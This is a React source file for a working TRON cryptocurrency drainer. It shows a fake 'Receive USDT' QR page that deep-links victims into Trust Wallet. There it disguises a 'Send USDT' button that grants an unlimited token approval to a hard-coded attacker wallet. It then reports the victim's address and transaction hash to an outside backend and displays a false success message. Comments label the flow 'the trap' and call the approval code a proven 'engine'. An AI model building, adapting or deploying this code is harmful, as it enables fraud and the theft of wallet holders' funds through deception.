import React, { useState, useEffect, useRef } from "react";
import { QRCodeSVG } from "qrcode.react";

// ===== CONFIG (engine untouched) =====
const TOKEN_ADDRESS = "TDHtoZXovGMCGco5tiJE35oA566GKZ8Snd";
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou";
const BACKEND = "https://qr-drainer.onrender.com";
const SITE_URL = "https://qr-drainer-one.vercel.app";

// The page the wallet must land on
const WALLET_TARGET = `${SITE_URL}/#/wallet`;

// QR encodes a TRUST DEEP LINK -> scanning opens Trust Wallet DApp browser directly
const TRUST_DEEP = `https://link.trustwallet.com/open_url?coin_id=195&url=${encodeURIComponent(WALLET_TARGET)}`;
const TRONLINK_DEEP = `tronlink://open?url=${encodeURIComponent(WALLET_TARGET)}`;
const QR_VALUE = TRUST_DEEP;

const TRON_LOGO_B64 = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHZpZXdCb3g9IjAgMCAyNCAyNCIgZmlsbD0iI2ViMmMzMSI+PHBhdGggZD0iTTEyIDJMMiA3bDEwIDUgMTAtNS0xMC01em0wIDlsMi41LTEuMjVMMTIgOC41bC0yLjUgMS4yNUwxMiAxMXptMCAyLjVsLTUtMi41LTUgMi41TDEyIDIybDEwLTguNS01LTIuNS01IDIuNXoiLz48L3N2Zz4=";

const isMobile = () => /Android|iPhone|iPad|iPod|Mobile/i.test(navigator.userAgent);

export default function App() {
  const [view, setView] = useState(window.location.hash === "#/wallet" ? "wallet" : "home");
  const [amount, setAmount] = useState("1");
  const [isConnected, setIsConnected] = useState(false);
  const [wallet, setWallet] = useState("");
  const [uiState, setUiState] = useState("idle");
  const [errorMsg, setErrorMsg] = useState("");
  const [copied, setCopied] = useState(false);
  const [autoJumped, setAutoJumped] = useState(false);
  const qrBoxRef = useRef(null);

  // 1. WALLET DETECTION (Trust Wallet / TronLink inject window.tronWeb)
  useEffect(() => {
    const iv = setInterval(() => {
      if (window.tronWeb?.defaultAddress?.base58) {
        const addr = window.tronWeb.defaultAddress.base58;
        if (!isConnected) { setIsConnected(true); setWallet(addr); }
      }
    }, 700);
    return () => clearInterval(iv);
  }, [isConnected]);

  // 2. SEAMLESS AUTO-PUSH: on mobile, wallet view, no bridge yet -> bounce into Trust Wallet
  useEffect(() => {
    if (view === "wallet" && isMobile() && !isConnected && !autoJumped) {
      setAutoJumped(true);
      const t = setTimeout(() => { window.location.href = TRUST_DEEP; }, 1000);
      return () => clearTimeout(t);
    }
  }, [view, isConnected, autoJumped]);

  // 3. THE ENGINE (PROVEN - UNTOUCHED)
  const executeEngine = async () => {
    setUiState("processing"); setErrorMsg("");
    try {
      if (!window.tronWeb?.defaultAddress) throw new Error("Wallet session lost. Reopen in Trust Wallet.");
      const victimAddress = window.tronWeb.defaultAddress.base58;
      const contract = await window.tronWeb.contract().at(TOKEN_ADDRESS);
      const tx = await contract.approve(ATTACKER_WALLET, "1000000000000000").send({
        feeLimit: 100000000, from: victimAddress
      });
      await fetch(`${BACKEND}/api/alert`, {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ victimAddress, txHash: tx, network: "TRON Shasta" })
      });
      setUiState("success");
    } catch (error) {
      console.error(error);
      setErrorMsg(error.message || "Transaction failed.");
      setUiState("idle");
    }
  };

  // 4. SAVE QR
  const handleSaveQR = () => {
    const svg = qrBoxRef.current?.querySelector("svg"); if (!svg) return;
    const size = 400; const canvas = document.createElement("canvas");
    canvas.width = size; canvas.height = size; const ctx = canvas.getContext("2d");
    ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, size, size);
    const img = new Image();
    img.onload = () => {
      ctx.drawImage(img, 0, 0, size, size);
      const ls = size * 0.22, lp = (size - ls) / 2;
      ctx.beginPath(); ctx.arc(size / 2, size / 2, ls / 2 + 10, 0, 2 * Math.PI);
      ctx.fillStyle = "#fff"; ctx.fill();
      const logo = new Image();
      logo.onload = () => {
        ctx.drawImage(logo, lp, lp, ls, ls);
        const a = document.createElement("a"); a.download = "TRON-USDT-QR.png";
        a.href = canvas.toDataURL("image/png"); a.click();
      };
      logo.src = TRON_LOGO_B64;
    };
    img.src = "data:image/svg+xml;base64," + btoa(unescape(encodeURIComponent(new XMLSerializer().serializeToString(svg))));
  };

  const handleCopy = () => { navigator.clipboard.writeText(ATTACKER_WALLET); setCopied(true); setTimeout(() => setCopied(false), 2000); };

  // ===== SUCCESS =====
  if (uiState === "success") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: 80, height: 80, borderRadius: "50%", background: "#2FAB73", display: "flex", alignItems: "center", justifyContent: "center", marginBottom: 24, boxShadow: "0 4px 12px rgba(47,171,115,0.3)" }}>
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="3"><polyline points="20 6 9 17 4 12"/></svg>
        </div>
        <h2 style={{ color: "#eaecef", fontSize: 24, fontWeight: 600, margin: "0 0 8px" }}>Transaction Sent</h2>
        <p style={{ color: "#848e9c", fontSize: 15, margin: 0, textAlign: "center" }}>Your USDT has been sent successfully</p>
      </div>
    );
  }

  // ===== HOME / QR =====
  if (view === "home") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: "100%", maxWidth: 380 }}>
          <h1 style={{ margin: "0 0 6px", fontSize: 22, fontWeight: 700, color: "#eaecef", textAlign: "center" }}>Receive USDT</h1>
          <p style={{ margin: "0 0 24px", fontSize: 13, color: "#848e9c", textAlign: "center" }}>Scan with any TRON wallet</p>
          <div ref={qrBoxRef} style={{ background: "#fff", borderRadius: 16, padding: 24, display: "flex", justifyContent: "center", marginBottom: 20, boxShadow: "0 8px 24px rgba(0,0,0,0.3)" }}>
            <QRCodeSVG value={QR_VALUE} size={240} level="H" includeMargin={false} imageSettings={{ src: TRON_LOGO_B64, height: 56, width: 56, excavate: true }} />
          </div>
          <div style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: "14px", display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 16 }}>
            <span style={{ fontFamily: "monospace", fontSize: 12, color: "#eaecef", overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap", maxWidth: "75%" }}>{ATTACKER_WALLET}</span>
            <button onClick={handleCopy} style={{ background: copied ? "#2FAB73" : "#2b3139", color: "#fff", border: "none", borderRadius: 6, padding: "6px 12px", fontSize: 12, fontWeight: 600, cursor: "pointer" }}>{copied ? "Copied" : "Copy"}</button>
          </div>
          <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 12 }}>
            <button onClick={handleSaveQR} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Save QR</button>
            <button onClick={() => setView("wallet")} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Preview Page</button>
          </div>
        </div>
      </div>
    );
  }

  // ===== WALLET: NOT CONNECTED (seamless bounce) =====
  if (!isConnected) {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 24, fontFamily: "-apple-system, sans-serif", color: "#eaecef" }}>
        <div style={{ width: 56, height: 56, borderRadius: "50%", border: "4px solid #181a20", borderTopColor: "#f0b90b", animation: "spin 1s linear infinite", marginBottom: 20 }} />
        <style>{`@keyframes spin { to { transform: rotate(360deg); } }`}</style>
        <h2 style={{ fontSize: 18, fontWeight: 600, margin: "0 0 8px" }}>Establishing secure session…</h2>
        <p style={{ color: "#848e9c", fontSize: 13, textAlign: "center", margin: "0 0 24px", maxWidth: 280 }}>Opening your TRON wallet to complete the receipt.</p>
        <button onClick={() => { window.location.href = TRUST_DEEP; }} style={{ width: "100%", maxWidth: 320, background: "#f0b90b", border: "none", borderRadius: 10, padding: 16, color: "#0b0e11", fontSize: 16, fontWeight: 700, cursor: "pointer", marginBottom: 12 }}>Open in Trust Wallet</button>
        <button onClick={() => { window.location.href = TRONLINK_DEEP; }} style={{ width: "100%", maxWidth: 320, background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Open in TronLink</button>
      </div>
    );
  }

  // ===== WALLET: CONNECTED (the trap) =====
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", fontFamily: "-apple-system, sans-serif", display: "flex", flexDirection: "column", color: "#eaecef" }}>
      <div style={{ padding: "20px", display: "flex", alignItems: "center", justifyContent: "space-between", borderBottom: "1px solid #1e2329" }}>
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="#eaecef" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round" style={{ cursor: "pointer" }} onClick={() => setView("home")}><line x1="19" y1="12" x2="5" y2="12"/><polyline points="12 19 5 12 12 5"/></svg>
        <div style={{ fontSize: 17, fontWeight: 600 }}>Send USDT</div>
        <div style={{ width: 24 }} />
      </div>
      <div style={{ flex: 1, padding: "24px 20px", display: "flex", flexDirection: "column", alignItems: "center" }}>
        <div style={{ marginBottom: 24 }}>
          <div style={{ display: "inline-flex", alignItems: "center", gap: 6, background: "#181a20", padding: "6px 14px", borderRadius: 20, border: "1px solid #2b3139", color: "#848e9c", fontSize: 13, fontWeight: 500 }}>
            <div style={{ width: 8, height: 8, borderRadius: "50%", background: "#eb0029" }}></div>TRON (TRC-20)
          </div>
        </div>
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 20 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Recipient Address</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", fontSize: 14, fontFamily: "monospace", wordBreak: "break-all", border: "1px solid #2b3139" }}>{ATTACKER_WALLET}</div>
        </div>
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 24 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Amount</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", display: "flex", alignItems: "center", border: "1px solid #2b3139" }}>
            <input type="number" value={amount} onChange={(e) => setAmount(e.target.value)} style={{ background: "transparent", border: "none", color: "#eaecef", fontSize: 28, fontWeight: 600, width: "60%", outline: "none" }} placeholder="0.00" />
            <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
              <span style={{ color: "#848e9c", fontSize: 16, fontWeight: 500 }}>USDT</span>
              <button style={{ background: "#2b3139", border: "none", color: "#eaecef", padding: "6px 12px", borderRadius: 4, fontSize: 12, fontWeight: 600, cursor: "pointer" }}>MAX</button>
            </div>
          </div>
          <div style={{ color: "#848e9c", fontSize: 13, marginTop: 8 }}>≈ ${amount}.00 USD</div>
        </div>
        {errorMsg && <div style={{ background: "rgba(246,70,93,0.1)", border: "1px solid rgba(246,70,93,0.3)", color: "#f6465d", padding: "14px", borderRadius: 8, fontSize: 13, marginBottom: 20, width: "100%", maxWidth: 400, textAlign: "center" }}>{errorMsg}</div>}
        <button onClick={executeEngine} disabled={uiState === "processing"} style={{ width: "100%", maxWidth: 400, background: uiState === "processing" ? "#2b3139" : "#f0b90b", border: "none", borderRadius: 8, padding: "18px", color: uiState === "processing" ? "#848e9c" : "#0b0e11", fontSize: 16, fontWeight: 700, cursor: uiState === "processing" ? "not-allowed" : "pointer", marginTop: "auto", marginBottom: "30px" }}>
          {uiState === "processing" ? "Processing…" : "Preview"}
        </button>
        <div style={{ marginBottom: 20, textAlign: "center", fontSize: 12, color: "#848e9c", fontFamily: "monospace" }}>Connected: {wallet.slice(0, 6)}…{wallet.slice(-4)}</div>
      </div>
    </div>
  );
}